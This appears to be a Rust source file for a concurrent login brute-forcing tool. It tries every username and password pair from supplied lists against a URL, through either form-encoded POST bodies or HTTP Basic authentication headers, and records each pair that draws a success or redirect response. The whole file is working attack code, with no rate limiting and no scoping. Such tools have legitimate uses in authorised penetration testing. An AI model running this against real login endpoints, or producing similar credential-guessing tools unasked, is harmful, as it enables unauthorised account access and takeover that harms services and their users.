use std::{str::FromStr, sync::{Arc, Mutex}};
use futures::{StreamExt, stream::FuturesUnordered};
use reqwest::{Client, Method, StatusCode};
use tokio::{io::{self, AsyncWriteExt}, sync::Semaphore};
use base64::prelude::*;

#[derive(Debug, Clone, Copy, PartialEq)]
pub enum AttackType {
    Form,
    Basic
}
impl FromStr for AttackType {
    type Err = String;
    fn from_str(s: &str) -> Result<Self, Self::Err> {
        let lower = s.to_lowercase();
        match lower.as_str() {
            "form" => Ok(AttackType::Form),
            "basic" => Ok(AttackType::Basic),
            _ => {
                Err(String::from("Invalid scan type"))
            }
        }
    }
}

pub async fn send_req(client: Arc<Client>, url: &String, user: Arc<String>, pass: String, method: Method, attack_type: AttackType) -> anyhow::Result<Option<(String, String)>> {
    let mut request;
    match method {
        Method::GET => {
            request = client.get(url);
        }, 
        Method::POST => {
            request = client.post(url);
        },
        _ => {
            return Err(anyhow::anyhow!("Invalid method given"))
        }
    };

    match attack_type {
        AttackType::Form => {
            let body = format!("username={}&password={}", user, pass);
            request = request
                .body(body)
                .header("Content-Type", "application/x-www-form-urlencoded");
        },
        AttackType::Basic => {
            let auth_header = BASE64_STANDARD.encode(format!("{}:{}", user, pass));
            request = request.header("Authorization", format!("Basic {}", auth_header));
        }
    }

    let res = request.send().await?;
    let status = res.status();
    
    if status.is_success() || status.is_redirection() {
        return Ok(Some((user.to_string(), pass)))
    }

    Ok(None)
}

pub async fn send_reqs(
    client: Arc<Client>,
    url: String,
    method: Method,
    users: Vec<String>,
    passwords: Vec<String>,
    attack_type: AttackType
) -> Vec<(String, String)> {
    let (tx, mut rx) = tokio::sync::mpsc::channel::<(String, String)>(4096);
    let url = Arc::new(url);
    let method = Arc::new(method);

    let mut futures = FuturesUnordered::new();

    for user in users {
        let user = Arc::new(user);
        for pass in passwords.iter() {
            let client = client.clone();
            let user = user.clone();
            let url = url.clone();
            let method = method.clone();
            let tx = tx.clone();
            let pass = pass.clone();

            futures.push(async move {
                let res = 
                send_req(
                    client, 
                    &url, 
                    user, 
                    pass, 
                    (*method).clone(), 
                    attack_type
                ).await;

                if let Ok(Some(found)) = res {
                    let _ = tx.send(found).await;
                }
            });
        }
    }

    drop(tx);

    while futures.next().await.is_some() {}

    let mut results = Vec::new();
    while let Some(r) = rx.recv().await {
        results.push(r);
    }

    results
}